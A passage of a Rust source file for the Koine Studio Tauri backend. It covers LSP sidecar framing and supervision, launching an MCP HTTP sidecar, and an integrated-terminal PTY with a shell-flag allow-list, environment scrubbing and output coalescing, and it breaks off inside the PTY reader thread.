// Koine Studio — Rust LSP-sidecar broker.
//
// Spawns the Koine language server (`koine lsp`) lazily on `lsp_start`, owns its
// stdin behind a Mutex in managed state, runs a dedicated reader thread that parses
// Content-Length framed JSON-RPC off the child's stdout and re-emits each body as a
// Tauri event (`lsp://message`, `lsp://exit`), and exposes `lsp_send` to write framed
// JSON-RPC to the child. No async runtime — just std::process + std::thread + std::io.
//
// The sidecar is supervised: if the child exits unexpectedly the reader thread
// relaunches it (bounded retries with a short backoff), swaps in the fresh stdin,
// starts a new reader thread, and emits `lsp://restart` so the frontend can re-run
// `initialize` and re-open its document. An intentional shutdown (the `lsp_stop`
// command, or `shutdown`/`exit` flowing through `lsp_send`) sets a flag that
// suppresses the restart so teardown stays clean. `lsp://exit` is emitted only once
// the retry budget is exhausted (or after a clean stop).

mod acp;
mod collab;
mod env_scrub;
mod noise;
mod roots;
// `pub` unlike its siblings: this module is a self-contained security primitive, and exporting it
// from the crate root is the honest description — it is the containment rule, meant to be reachable
// from every module that touches a third-party path. The four workspace-mutation commands below
// (`list_dir`, `create_file`, `create_folder`, `move_entry`) are its first in-crate consumers.
pub mod paths;

use crate::paths::{contained_path, PathEscape};
use std::io::{self, BufRead, BufReader, Read, Write};
use std::path::PathBuf;
use std::process::{Child, ChildStdin, Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{mpsc, Arc, Condvar, Mutex};
use std::time::{Duration, Instant};

// `portable-pty` (WezTerm) abstracts Unix openpty + Windows ConPTY behind one API. Its `Child`
// trait collides by name with `std::process::Child`, so it is imported under an alias.
use portable_pty::{native_pty_system, Child as PtyChild, CommandBuilder, MasterPty, PtySize};
use tauri::{AppHandle, Emitter, Manager, State};

/// Maximum number of relaunch attempts after an unexpected sidecar exit.
const MAX_RESTART_RETRIES: u32 = 3;
/// Backoff between relaunch attempts.
const RESTART_BACKOFF: Duration = Duration::from_millis(500);

// --- managed state ----------------------------------------------------------

#[derive(Default)]
struct LspState {
    /// stdin handle of the running child; None until `lsp_start` succeeds.
    stdin: Mutex<Option<ChildStdin>>,
    /// keep the Child so it is not dropped; lets us guard against a double start.
    child: Mutex<Option<Child>>,
    /// set once the user/app asks to stop; suppresses auto-restart on child exit.
    shutting_down: Arc<AtomicBool>,
}

/// The resolved MCP endpoint returned to the frontend (issue #735 follow-up): the loopback URL the
/// sidecar bound plus whether the host had to fall back to an OS-assigned port because the requested
/// one was busy. `requestedPort` is echoed for diagnostics; the TS `Platform` keeps only `url`+`fallback`
/// (it reads the requested port back from the `mcpPort` setting). Serialized camelCase for the frontend.
#[derive(serde::Serialize, Clone)]
#[serde(rename_all = "camelCase")]
struct McpEndpointInfo {
    /// The `http://HOST:PORT/mcp` URL an MCP client connects to.
    url: String,
    /// The port the frontend asked for (`0` = OS-assigned). Echoed for diagnostics.
    requested_port: u16,
    /// True when `requested_port` was a specific busy port and the server fell back to an OS-assigned one.
    fallback: bool,
}

/// State for the MCP HTTP sidecar (`koine mcp --http`). Unlike the LSP child this is a fire-and-
/// forget HTTP server: there is no stdin piping or framing — we just keep the child alive and read
/// its stderr to scrape the loopback URL it binds, so the UI can show a copy-paste `mcp.json`.
#[derive(Default)]
struct McpState {
    /// keep the Child so it is not dropped; lets `mcp_endpoint` guard against a double start.
    child: Mutex<Option<Child>>,
    /// the scraped `http://HOST:PORT/mcp` endpoint, once the sidecar announces it on stderr. An
    /// `Arc` so the stderr-reader thread can own a clone (managed `State` is not `'static`).
    endpoint: Arc<Mutex<Option<String>>>,
    /// the resolved endpoint info, cached once the sidecar comes up so a later `mcp_endpoint` call is
    /// idempotent (returns the running server verbatim without re-spawning or re-waiting). Cleared by
    /// `mcp_stop`. Carries the `fallback` flag so the UI's busy-port warning survives a re-open.
    info: Mutex<Option<McpEndpointInfo>>,
    /// serializes endpoint resolution. The busy-port fallback reaps the dead child and respawns across
    /// two `spawn_and_wait_for_endpoint` calls; without this a second concurrent `mcp_endpoint` could
    /// interleave between the reap and the respawn and the two callers would kill each other's servers.
    /// Held for the whole of `mcp_endpoint`, so a second caller blocks then hits the cached-`info` path.
    resolving: Mutex<()>,
}

/// State for the integrated terminal's pseudo-terminal (PTY). Unlike the LSP child this is a raw
/// byte stream with no framing and — deliberately — no supervision: a shell that exits should just
/// close the terminal (`pty://exit`), never relaunch. We keep the master end (to resize and feed
/// keystrokes) plus the spawned child (to kill on stop and reap its exit code) behind Mutexes so the
/// Tauri commands and the reader thread can share them. `Box<dyn Trait + Send>` boxes erase the
/// platform-specific PTY backend; `Mutex<Option<_>>::default()` is `None` regardless of the inner
/// type, so `#[derive(Default)]` still applies.
#[derive(Default)]
struct PtyState {
    /// The master side of the PTY; `None` until `pty_start`. Held so `pty_resize` can resize it and
    /// so it is dropped (closing the PTY) on stop.
    master: Mutex<Option<Box<dyn MasterPty + Send>>>,
    /// The writer onto the PTY master (taken once from `master.take_writer()`); `pty_write` feeds
    /// keystrokes through it. Kept separate so writing does not contend the master lock with resize.
    writer: Mutex<Option<Box<dyn Write + Send>>>,
    /// The spawned shell child; kept so `pty_stop` can kill it and the reader thread can `wait()` it
    /// to recover the real exit code for `pty://exit`.
    child: Mutex<Option<Box<dyn PtyChild + Send + Sync>>>,
    /// Set once the user/app asks to stop; tells the reader thread the EOF was intentional so it
    /// reports a clean exit (0) rather than trying to reap a child `pty_stop` already took.
    shutting_down: Arc<AtomicBool>,
    /// Flow-control gate for the reader thread (#441). When the inner `bool` is `true` the reader parks
    /// on the `Condvar` before its next `read`, so it stops draining the PTY: the kernel buffer fills
    /// and the shell blocks on write — real backpressure. `pty_pause` sets it; `pty_resume` (and
    /// `pty_stop`) clear it and `notify` so the reader wakes. Shared `Arc` so the reader thread owns a
    /// clone (managed `State` is not `'static`).
    paused: Arc<(Mutex<bool>, Condvar)>,
}

// --- pure framing functions (the cargo test gate) ---------------------------

/// Write one LSP frame: `Content-Length: N\r\n\r\n<body>` where N is the BYTE length.
/// Flushes so the child sees the message immediately.
fn write_frame<W: Write>(w: &mut W, body: &str) -> io::Result<()> {
    let bytes = body.as_bytes();
    write!(w, "Content-Length: {}\r\n\r\n", bytes.len())?;
    w.write_all(bytes)?;
    w.flush()
}

/// Read one LSP frame. Returns `Ok(Some(body))` on a full message, `Ok(None)` on a
/// clean EOF (no bytes before a header), and `Err` on malformed input / IO error.
/// Header lines may be split across reads (handled by `read_line`); the body is read
/// with `read_exact`, which loops over split reads internally.
fn read_frame<R: BufRead>(r: &mut R) -> io::Result<Option<String>> {
    let mut content_length: Option<usize> = None;
    loop {
        let mut line = String::new();
        let n = r.read_line(&mut line)?;
        if n == 0 {
            // EOF. If we already saw a header this frame is truncated; otherwise clean EOF.
            return if content_length.is_some() {
                Err(io::Error::new(
                    io::ErrorKind::UnexpectedEof,
                    "EOF mid-header",
                ))
            } else {
                Ok(None)
            };
        }
        let trimmed = line.trim_end_matches(['\r', '\n']);
        if trimmed.is_empty() {
            // blank line => end of headers
            break;
        }
        // Header is `Key: Value`. Match the key case-insensitively per the LSP/HTTP
        // convention; ignore any other header (e.g. Content-Type).
        if let Some((key, value)) = trimmed.split_once(':') {
            if key.trim().eq_ignore_ascii_case("content-length") {
                let v: usize = value.trim().parse().map_err(|_| {
                    io::Error::new(io::ErrorKind::InvalidData, "bad Content-Length")
                })?;
                content_length = Some(v);
            }
        }
    }

    let len = content_length
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "missing Content-Length"))?;
    let mut buf = vec![0u8; len];
    r.read_exact(&mut buf)?;
    String::from_utf8(buf)
        .map(Some)
        .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))
}

// --- supervision decision (pure, unit-tested) -------------------------------

/// Decide whether the supervisor should relaunch the sidecar after it exited.
/// Pure so the policy is testable without spawning a real process:
/// - never restart during an intentional shutdown,
/// - otherwise restart while attempts already made is below the retry budget.
///
/// `attempts_made` is the number of relaunches already tried this supervision
/// session (0 on the first unexpected exit).
fn should_restart(shutting_down: bool, attempts_made: u32, max_retries: u32) -> bool {
    if shutting_down {
        return false;
    }
    attempts_made < max_retries
}

// --- sidecar resolution -----------------------------------------------------

/// How to launch the `koine` tooling backend that powers both the LSP sidecar and the
/// MCP server.
#[derive(Debug, PartialEq)]
enum KoineLauncher {
    /// A self-contained `koine` executable (env override or the bundled externalBin).
    Bin(PathBuf),
    /// Dev fallback: `dotnet <repo>/src/Koine.Cli/bin/Debug/net11.0/Koine.Cli.dll`.
    DevDll,
}

/// Choose how to launch `koine`, in priority order: an explicit env override, then the
/// binary the Tauri bundler dropped next to the app executable, then the dev Debug DLL.
fn pick_koine_launcher(env_bin: Option<String>, bundled: Option<PathBuf>) -> KoineLauncher {
    match (env_bin, bundled) {
        (Some(b), _) => KoineLauncher::Bin(PathBuf::from(b)),
        (None, Some(p)) => KoineLauncher::Bin(p),
        (None, None) => KoineLauncher::DevDll,
    }
}

/// The Tauri bundler drops `externalBin: ["binaries/koine"]` next to the app
/// executable as plain `koine[.exe]` — probe for it there.
fn bundled_koine_path() -> Option<PathBuf> {
    let exe = std::env::current_exe().ok()?;
    let p = exe
        .parent()?
        .join(format!("koine{}", std::env::consts::EXE_SUFFIX));
    launchable_sidecar(p)
}

/// Whether a bundled-sidecar candidate is actually launchable. A dev checkout keeps a
/// gitignored ZERO-BYTE placeholder at `binaries/koine-<triple>` (tauri_build's externalBin
/// existence check requires the file), and the build copies it next to the dev executable as
/// `koine` — where it would shadow the Debug-DLL fallback and make every LSP/MCP spawn fail
/// with EACCES. An empty file can never be a real sidecar, so treat it as absent.
fn launchable_sidecar(p: PathBuf) -> Option<PathBuf> {
    match std::fs::metadata(&p) {
        Ok(m) if m.is_file() && m.len() > 0 => Some(p),
        _ => None,
    }
}

/// Resolve how to launch the language server, tried in order: the `KOINE_LSP` env override (a
/// self-contained `koine` binary), then the bundled `koine` binary dropped next to the app
/// executable by the Tauri bundler, then the Debug DLL via `dotnet` resolved relative to this crate.
fn resolve_sidecar_command() -> Command {
    match pick_koine_launcher(std::env::var("KOINE_LSP").ok(), bundled_koine_path()) {
        KoineLauncher::Bin(bin) => {
            let mut c = Command::new(bin);
            c.arg("lsp");
            c
        }
        KoineLauncher::DevDll => {
            // CARGO_MANIFEST_DIR = .../tooling/koine-studio/src-tauri
            // -> ../../../src/Koine.Cli/bin/Debug/net11.0/Koine.Cli.dll
            let dll = concat!(
                env!("CARGO_MANIFEST_DIR"),
                "/../../../src/Koine.Cli/bin/Debug/net11.0/Koine.Cli.dll"
            );
            let mut c = Command::new("dotnet");
            c.arg(dll).arg("lsp");
            c
        }
    }
}

/// The CLI args that launch the MCP HTTP server on `port` (`0` = OS-assigned loopback port). Pure, so
/// the arg vector is unit-tested without spawning a process (the existing `cargo test` gate convention).
fn mcp_launch_args(port: u16) -> [String; 4] {
    [
        "mcp".to_string(),
        "--http".to_string(),
        "--port".to_string(),
        port.to_string(),
    ]
}

/// Resolve how to launch the MCP HTTP server on `port`. Mirrors [`resolve_sidecar_command`], tried in
/// order: the `KOINE_MCP` (then `KOINE_LSP`) env override (the same self-contained `koine` binary), then
/// the bundled `koine` binary dropped next to the app executable by the Tauri bundler, then the
/// Debug DLL via `dotnet`. The server is asked to bind the requested loopback `port` (`0` = OS-assigned)
/// and announce it on stderr, which `mcp_endpoint` scrapes.
fn resolve_mcp_command(port: u16) -> Command {
    let mcp_args = mcp_launch_args(port);
    let env_bin = std::env::var("KOINE_MCP")
        .or_else(|_| std::env::var("KOINE_LSP"))
        .ok();
    match pick_koine_launcher(env_bin, bundled_koine_path()) {
        KoineLauncher::Bin(bin) => {
            let mut c = Command::new(bin);
            c.args(&mcp_args);
            c
        }
        KoineLauncher::DevDll => {
            let dll = concat!(
                env!("CARGO_MANIFEST_DIR"),
                "/../../../src/Koine.Cli/bin/Debug/net11.0/Koine.Cli.dll"
            );
            let mut c = Command::new("dotnet");
            c.arg(dll).args(&mcp_args);
            c
        }
    }
}

/// Extract the announced MCP endpoint URL from one stderr line. `HttpHost` prints
/// `[koine-mcp] http://127.0.0.1:PORT/mcp`; any other line (Kestrel's own startup logs included)
/// yields `None`. Pure so the scrape policy is unit-tested without spawning a process.
fn parse_mcp_endpoint(line: &str) -> Option<String> {
    let rest = line.split_once("[koine-mcp]")?.1.trim();
    if rest.starts_with("http://") || rest.starts_with("https://") {
        Some(rest.to_string())
    } else {
        None
    }
}

// --- terminal shell resolution ----------------------------------------------

/// Decide which shell program (and args) the integrated terminal should spawn. Pure so the policy is
/// unit-tested without opening a PTY: both the user's `$SHELL` and the password-database shell
/// (recovered from `getpwuid` by the caller) are passed in.
///
/// On **Unix** the program is chosen `$SHELL` → `passwd_shell` → `/bin/sh`, and it is spawned as a
/// **login** shell (`-l`). This is the fix for a bundled `.app` launched from Finder/Dock: macOS hands
/// GUI processes a stripped `launchd` environment with no `$SHELL` and a `PATH` that lacks Homebrew
/// (`/opt/homebrew/bin`, `/usr/local/bin`). Recovering the user's real shell from the password database
/// and running it as a login shell makes it source `~/.zprofile`/`~/.bash_profile`, so `PATH` is
/// populated and `git`/`dotnet` resolve — matching how VS Code/iTerm behave.
///
/// On **Windows** the path is unchanged: an explicit `$SHELL` (rare) is used verbatim, else `cmd`, and
/// no login flag is added. (Empty strings are treated as "unset" so a stray `SHELL=` doesn't win.)
///
/// `args_override` lets the caller (the Studio `terminal.shellArgs` setting, #467) supply the shell's
/// arguments: when it is `Some` and non-empty it is used verbatim on Unix in place of `-l`, so a bash
/// user who keeps `PATH`/aliases only in `~/.bashrc` can opt into `["-l", "-i"]`. An absent or empty
/// override keeps the default `["-l"]` login shell, so #462's fix is unchanged by default. Windows
/// ignores the override (its spawn path adds no args regardless).
fn resolve_shell_command(
    os_shell: Option<&str>,
    passwd_shell: Option<&str>,
    args_override: Option<&[String]>,
) -> (String, Vec<String>) {
    // Treat a blank entry as "unset" so a stray `SHELL=` doesn't win over the recovered shell.
    // A relative `$SHELL` is ignored too: it would be resolved against the terminal's cwd — the opened
    // workspace — which is how a cloned repository would plant the "shell" (#2082).
    let os_shell = os_shell.filter(|s| !s.is_empty() && std::path::Path::new(s).is_absolute());
    let passwd_shell = passwd_shell.filter(|s| !s.is_empty());

    // `cfg!(windows)` is a const, so the dead branch is eliminated rather than warned on.
    if cfg!(windows) {
        let program = os_shell.unwrap_or("cmd").to_string();
        return (program, Vec::new());
    }

    // Unix: prefer `$SHELL`, then the passwd-recovered shell (the GUI-launch case), then `/bin/sh`.
    let program = os_shell.or(passwd_shell).unwrap_or("/bin/sh").to_string();
    // A caller-supplied override replaces the args verbatim when non-empty (#467); otherwise `-l` makes
    // it a login shell so the user's profile runs and `PATH` is populated (#462) — the safe default.
    let args = match args_override {
        Some(over) if !over.is_empty() => over.to_vec(),
        _ => vec!["-l".to_string()],
    };
    (program, args)
}

/// The only flags the `terminal.shellArgs` setting (#467) may hand the shell. Anything else — `-c`, a
/// script path, an `--rcfile` — would let a compromised webview pick what the shell runs, so
/// [`build_shell_command`] refuses it (#2082). The list covers the setting's documented purpose: login
/// and/or interactive startup, with or without the user's rc files.
const ALLOWED_SHELL_ARGS: &[&str] = &[
    "-l",
    "--login",
    "-i",
    "--interactive",
    "-il",
    "-li",
    "--noprofile",
    "--norc",
];

/// What an interactive terminal needs beyond ADR 0027's agent pass-through list, and a login profile
/// seldom re-exports: the ssh-agent socket (`git push` over ssh), the display/session bus (`xdg-open`,
/// `code .`), colour support, and Windows' user/profile/PowerShell-module variables (plus
/// `CommonProgramFiles*`). None of these loads code or holds a secret value (#2082, ADR 0030).
const TERMINAL_EXTRA_ENV: &[&str] = &[
    "SSH_AUTH_SOCK",
    "DISPLAY",
    "WAYLAND_DISPLAY",
    "DBUS_SESSION_BUS_ADDRESS",
    "XDG_RUNTIME_DIR",
    "COLORTERM",
    "USERNAME",
    "USERDOMAIN",
    "COMPUTERNAME",
    "HOMEDRIVE",
    "HOMEPATH",
    "PSModulePath",
    "OS",
];

/// Build the integrated terminal's shell command from what the webview may choose — a `cwd` and an
/// optional args override — and nothing else (#2082, ADR 0030):
///
/// * the **program** is the user's login shell, resolved here by [`resolve_shell_command`] from the
///   host's own `$SHELL`/password database. The webview never names an executable;
/// * every **arg** must be in [`ALLOWED_SHELL_ARGS`], or the start is refused;
/// * the **cwd**, when given, must be an opened workspace root or under one (`roots::require_opened`,
///   ADR 0026). `None` lets the PTY layer use the user's home directory;
/// * the **environment** is cleared and refilled with ADR 0027's pass-through list
///   ([`env_scrub::scrub_env`] over `host_env`) plus [`TERMINAL_EXTRA_ENV`].
fn build_shell_command(
    cwd: Option<&str>,
    shell_args: Option<&[String]>,
    os_shell: Option<&str>,
    passwd_shell: Option<&str>,
    host_env: impl IntoIterator<Item = (String, String)>,
) -> Result<CommandBuilder, String> {
    if let Some(bad) = shell_args
        .unwrap_or_default()
        .iter()
        .find(|a| !ALLOWED_SHELL_ARGS.contains(&a.as_str()))
    {
        return Err(format!(
            "terminal shell argument {bad:?} is not allowed (allowed: {ALLOWED_SHELL_ARGS:?})"
        ));
    }
    if let Some(dir) = cwd {
        roots::require_opened(dir)?;
    }

    let (program, args) = resolve_shell_command(os_shell, passwd_shell, shell_args);
    let mut cmd = CommandBuilder::new(program);
    cmd.args(args);
    cmd.env_clear();
    let host_env: Vec<(String, String)> = host_env.into_iter().collect();
    let extras = host_env.iter().filter(|(n, _)| {
        TERMINAL_EXTRA_ENV.iter().any(|e| e.eq_ignore_ascii_case(n))
            || n.to_ascii_uppercase().starts_with("COMMONPROGRAMFILES")
    });
    for (name, value) in env_scrub::scrub_env(host_env.iter().cloned())
        .iter()
        .chain(extras)
    {
        cmd.env(name, value);
    }
    if let Some(dir) = cwd {
        cmd.cwd(dir);
    }
    Ok(cmd)
}

/// Recover the user's login shell from the password database (`getpwuid(getuid())->pw_shell`). Used
/// when the GUI-stripped launch environment has no `$SHELL`. Returns `None` on any lookup failure, a
/// blank entry, or a non-UTF-8 path, so the caller falls through to its own `/bin/sh` default. Non-Unix
/// targets have no password database, so this is always `None` there.
///
/// Uses `nix::unistd::User::from_uid`, which wraps the reentrant `getpwuid_r` — thread-safe and free of
/// the static-buffer data race that raw `getpwuid` carries, with no `unsafe`.
#[cfg(unix)]
fn passwd_login_shell() -> Option<String> {
    use nix::unistd::{Uid, User};
    let user = User::from_uid(Uid::current()).ok().flatten()?;
    let shell = user.shell.into_os_string().into_string().ok()?;
    if shell.is_empty() {
        None
    } else {
        Some(shell)
    }
}

#[cfg(not(unix))]
fn passwd_login_shell() -> Option<String> {
    None
}

// --- sidecar spawning + supervision -----------------------------------------

/// Spawn the sidecar process with the broker's standard stdio wiring and detach
/// its stdin/stdout. Returns the live `Child` plus its piped stdin and stdout.
fn spawn_sidecar() -> Result<(Child, ChildStdin, std::process::ChildStdout), String> {
    let mut cmd = resolve_sidecar_command();
    cmd.env("DOTNET_NOLOGO", "1")
        .env("DOTNET_CLI_TELEMETRY_OPTOUT", "1")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit());

    let mut child = cmd
        .spawn()
        .map_err(|e| format!("failed to spawn LSP: {e}"))?;
    let stdin = child.stdin.take().ok_or("no stdin on child")?;
    let stdout = child.stdout.take().ok_or("no stdout on child")?;
    Ok((child, stdin, stdout))
}

/// Spawn the reader/supervisor thread. It frames JSON-RPC off `stdout`, re-emits
/// each body as `lsp://message`, and on an unexpected child exit relaunches the
/// sidecar (bounded retries, short backoff), swaps the managed stdin, emits
/// `lsp://restart`, and continues reading the new child's stdout. `lsp://exit` is
/// emitted only when the retry budget is exhausted or a clean stop is in effect.
fn spawn_reader_thread(
    app: AppHandle,
    mut stdout: std::process::ChildStdout,
    shutting_down: Arc<AtomicBool>,
) {
    std::thread::spawn(move || {
        // attempts_made counts relaunches performed in this supervision session.
        let mut attempts_made: u32 = 0;
        loop {
            let mut reader = BufReader::new(stdout);
            let clean_eof = loop {
                match read_frame(&mut reader) {
                    Ok(Some(body)) => {
                        let _ = app.emit("lsp://message", body);
                    }
                    Ok(None) => break true, // clean EOF
                    Err(_) => break false,  // malformed / IO error
                }
            };

            // The child's stdout is gone; decide whether to relaunch.
            if !should_restart(
                shutting_down.load(Ordering::SeqCst),
                attempts_made,
                MAX_RESTART_RETRIES,
            ) {
                let code = if shutting_down.load(Ordering::SeqCst) || clean_eof {
                    0i32
                } else {
                    -1i32
                };
                let _ = app.emit("lsp://exit", code);
                return;
            }

            // Try to relaunch, consuming one attempt per spawn try and honouring the
            // retry budget and a shutdown that may race in during the backoff.
            let state = app.state::<LspState>();
            let new_stdout = loop {
                std::thread::sleep(RESTART_BACKOFF);
                attempts_made += 1;

                if shutting_down.load(Ordering::SeqCst) {
                    let _ = app.emit("lsp://exit", 0i32);
                    return;
                }

                match spawn_sidecar() {
                    Ok((child, stdin, new_stdout)) => {
                        // Swap in fresh handles under the same locks used by lsp_start.
                        if let Ok(mut g) = state.stdin.lock() {
                            *g = Some(stdin);
                        }
                        if let Ok(mut g) = state.child.lock() {
                            *g = Some(child);
                        }
                        break new_stdout;
                    }
                    Err(_) => {
                        // Spawn itself failed; retry until the budget is exhausted.
                        if !should_restart(
                            shutting_down.load(Ordering::SeqCst),
                            attempts_made,
                            MAX_RESTART_RETRIES,
                        ) {
                            let _ = app.emit("lsp://exit", -1i32);
                            return;
                        }
                    }
                }
            };

            stdout = new_stdout;
            let _ = app.emit("lsp://restart", ());
            // loop continues, reading the relaunched child's stdout.
        }
    });
}

// --- terminal PTY reader thread ---------------------------------------------

/// Pull the longest immediately-decodable UTF-8 prefix out of `carry`, returning it as a `String` and
/// leaving behind only a trailing *incomplete* multibyte sequence (at most 3 bytes) for the next read
/// to complete. This is what keeps a multibyte code point that straddles a 4 KB read boundary from
/// being corrupted: a naive per-read `from_utf8_lossy` would replace the split halves with U+FFFD,
/// but here the partial tail is retained until its continuation bytes arrive. Genuinely *invalid*
/// bytes (not a boundary split) are emitted lossily and drained, so `carry` can never grow unbounded
/// on malformed input. Returns `None` when nothing is emittable yet (empty, or only an incomplete
/// tail). Pure, so the boundary policy is unit-tested without opening a PTY.
fn take_decodable(carry: &mut Vec<u8>) -> Option<String> {
    let end = match std::str::from_utf8(carry) {
        Ok(s) => s.len(),
        Err(e) => match e.error_len() {
            None => e.valid_up_to(), // incomplete trailing sequence — keep it for next read
            Some(bad) => e.valid_up_to() + bad, // genuinely invalid bytes — emit lossily, don't retain
        },
    };
    if end == 0 {
        return None;
    }
    let chunk = String::from_utf8_lossy(&carry[..end]).into_owned();
    carry.drain(..end);
    Some(chunk)
}

/// Size window: flush the coalescer once this many bytes of decodable output have accumulated. ~16 KB
/// lets one IPC event carry ~four 4 KB reads' worth of output under flood, so a flooding command emits
/// roughly `bytes / 16 KB` `pty://data` events instead of one per read.
const PTY_FLUSH_BYTES: usize = 16 * 1024;
/// Time window: if no read arrives for this long, flush whatever is buffered so tiny interactive output
/// (a shell prompt, a short command's result) reaches the renderer at once instead of waiting for the
/// size window to fill. ~16 ms ≈ one frame, so the latency is imperceptible.
const PTY_FLUSH_WINDOW: Duration = Duration::from_millis(16);
/// Bound on the reader→coalescer channel (#441). A *bounded* channel makes the reader block on `send`
/// once the coalescer falls behind, so it stops draining the PTY and the kernel buffer fills — i.e. it
/// restores the automatic producer backpressure the old inline-emit reader had, and caps Rust-side
/// memory (≤ `cap × 4 KB`) under a flood even before the frontend's flow control kicks in.
const PTY_CHANNEL_CAPACITY: usize = 64;
/// Upper bound on how long the reader will stay parked for flow control (#441). The frontend resumes
/// within a frame or two in normal use (xterm drains its backlog in well under this), so the cap only
/// matters when the frontend vanishes mid-pause — a webview reload/crash during a flood. After it the
/// reader resumes reading so the shell's eventual EOF is still observed and the child reaped, rather
/// than leaking the shell + threads until the app exits.
const PTY_MAX_PAUSE: Duration = Duration::from_secs(10);

/// Coalesces decodable PTY text to bound the `pty://data` event rate under a high-throughput flood
/// (#441). The reader feeds each decodable chunk (from [`take_decodable`]); [`Coalescer::push`] buffers
/// it and returns a flush only once the buffer reaches [`PTY_FLUSH_BYTES`] — so one IPC event carries
/// many reads instead of one-per-4 KB. Between size flushes the reader flushes on the
/// [`PTY_FLUSH_WINDOW`] time window and on EOF via [`Coalescer::take`]; nothing is ever dropped. Pure,
/// so the size policy is unit-tested without opening a PTY.
struct Coalescer {
    buf: String,
    flush_threshold: usize,
}

impl Coalescer {
    fn new(flush_threshold: usize) -> Self {
        Self {
            buf: String::new(),
            flush_threshold,
        }
    }

    /// Append a decodable chunk; return the buffered text to emit once it reaches the size window, else
    /// `None` (held back for a later size/time/EOF flush).
    fn push(&mut self, chunk: &str) -> Option<String> {
        self.buf.push_str(chunk);
        if self.buf.len() >= self.flush_threshold {
            self.take()
        } else {
            None
        }
    }

    /// Take whatever is currently buffered (the time-window or EOF flush), or `None` when empty.
    fn take(&mut self) -> Option<String> {
        if self.buf.is_empty() {
            None
        } else {
            Some(std::mem::take(&mut self.buf))
        }
    }

    /// Whether anything is buffered. Lets the coalescer loop arm the time-window deadline only while it
    /// holds output, and otherwise block indefinitely — no idle wakeups when the shell is quiet.
    fn is_empty(&self) -> bool {
        self.buf.is_empty()
    }
}

/// End a PTY session: take the dead child out (returned so the caller can reap it for its exit code)
/// and clear the session's `writer`/`master`. Production entry point — see
/// [`take_pty_child_and_clear_handles_with_race_hook`] for the locking rationale.
fn take_pty_child_and_clear_handles<C, W, M>(
    child: &Mutex<Option<C>>,
    writer: &Mutex<Option<W>>,
    master: &Mutex<Option<M>>,
) -> Option<C> {
    take_pty_child_and_clear_handles_with_race_hook(child, writer, master, || {})
}

/// Take the dead child and clear `writer`/`master` while holding the `child` lock across the whole
/// teardown, so a concurrent `pty_start` (which takes the `child` lock first, then installs
/// `writer`/`master`) is fully serialized and can never have its freshly installed handles clobbered
/// here (#810). Lock order is `child` → `writer` → `master`, matching `pty_start`, so there is no
/// lock-order inversion; nothing on this path re-locks `child`, so no self-deadlock. The child is
/// reaped by the caller AFTER this returns (outside the lock), keeping the held critical section tight
/// so a new shell isn't delayed by the reap's `wait()`. Poisoned locks are recovered (the inner value
/// is just an `Option`, never left torn) so the handles are always cleared.
///
/// `on_race_window` runs while the `child` lock is held, after the child is taken and before the
/// handles are cleared — the exact window a racing `pty_start` would exploit. Production calls the
/// no-op wrapper [`take_pty_child_and_clear_handles`]; the unit tests pass a closure that drives a
/// concurrent start and asserts mutual exclusion. Generic over the handle types so the lock-ordering
/// is unit-tested without opening a real PTY (the existing test convention).
fn take_pty_child_and_clear_handles_with_race_hook<C, W, M>(
    child: &Mutex<Option<C>>,
    writer: &Mutex<Option<W>>,
    master: &Mutex<Option<M>>,
    on_race_window: impl FnOnce(),
) -> Option<C> {
    let mut child_guard = child.lock().unwrap_or_else(|e| e.into_inner());
    let reaped = child_guard.take();
    on_race_window();
    *writer.lock().unwrap_or_else(|e| e.into_inner()) = None;
    *master.lock().unwrap_or_else(|e| e.into_inner()) = None;
    drop(child_guard);
    reaped
}

/// Spawn the reader that drains the PTY master and relays it to the frontend, coalescing reads so a
/// flooding command (`yes`, `cat bigfile`) can't fire thousands of Tauri IPC events per second (#441).
///
/// Two threads, because a blocking `read` cannot also honour a flush timer:
/// - **Reader** — blocks on `read`, forwarding each 4 KB read to the coalescer over a *bounded* channel
///   ([`PTY_CHANNEL_CAPACITY`]); dropping the sender on EOF (or a read error) signals "no more output".
///   The bound means a reader outrunning the coalescer blocks on `send`, stops draining the PTY, and
///   lets the kernel buffer fill — automatic producer backpressure, capping Rust-side memory.
/// - **Coalescer** — drains the channel into a carry buffer, holds back any partial multibyte tail
///   until its continuation arrives (see [`take_decodable`]) so non-ASCII output isn't mojibake'd at
///   read boundaries, and emits one `pty://data` per flush: on the [`Coalescer`] size window, on the
///   [`PTY_FLUSH_WINDOW`] time window (armed only while it holds buffered output, so an idle shell costs
///   no wakeups), and on EOF. It also owns the exit handling: flush the remainder, reap the child to
///   recover its exit code, and emit `pty://exit` exactly once. Unlike the LSP sidecar there is **no**
///   supervision/relaunch — an exited shell simply closes the terminal. `std::thread` + `std::io` +
///   `std::sync::mpsc` only; no async runtime.
///
/// `paused` is the flow-control gate (#441): the reader parks on it before each read while the consumer
/// has asked the PTY to pause, so the kernel buffer fills and the shell blocks rather than the renderer
/// being swamped. The park is capped at [`PTY_MAX_PAUSE`] so a frontend that vanishes mid-pause can't
/// wedge the reader (and leak the shell) forever.
fn spawn_pty_reader_thread(
    app: AppHandle,
    mut reader: Box<dyn Read + Send>,
    shutting_down: Arc<AtomicBool>,
    paused: Arc<(Mutex<bool>, Condvar)>,
) {
    let (tx, rx) = mpsc::sync_channel::<Vec<u8>>(PTY_CHANNEL_CAPACITY);

    // Reader thread: raw bytes off the PTY → channel. Kept minimal so the only blocking calls are the
    // pause gate, the `read`, and a full-channel `send`; all coalescing/timing lives in the consumer.
    std::thread::spawn(move || {
        let mut buf = [0u8; 4096];
        loop {
            // Flow control (#441): park here while paused so we stop draining the PTY. The kernel PTY
            // buffer then fills and the shell blocks on write — real OS backpressure — until
            // `pty_resume`/`pty_stop` clears the flag and notifies. The `while` reblocks on a spurious
            // wakeup; the [`PTY_MAX_PAUSE`] deadline bounds the park so a vanished frontend (webview
            // reload/crash mid-pause) can't wedge the reader forever — after it we resume reading so the
            // shell's eventual EOF is still observed. Poison can't occur (the lock is only ever held to
            // flip a bool), but recover the inner guard rather than panicking the reader if it ever did.
            {
                let (lock, cv) = &*paused;
                let mut is_paused = lock.lock().unwrap_or_else(|e| e.into_inner());
                let deadline = Instant::now() + PTY_MAX_PAUSE;
                while *is_paused {
                    let now = Instant::now();
                    if now >= deadline {
                        // Paused too long — assume the frontend is gone and give up pausing entirely so
                        // the reader drains at full speed to EOF (a later resume/pause still works).
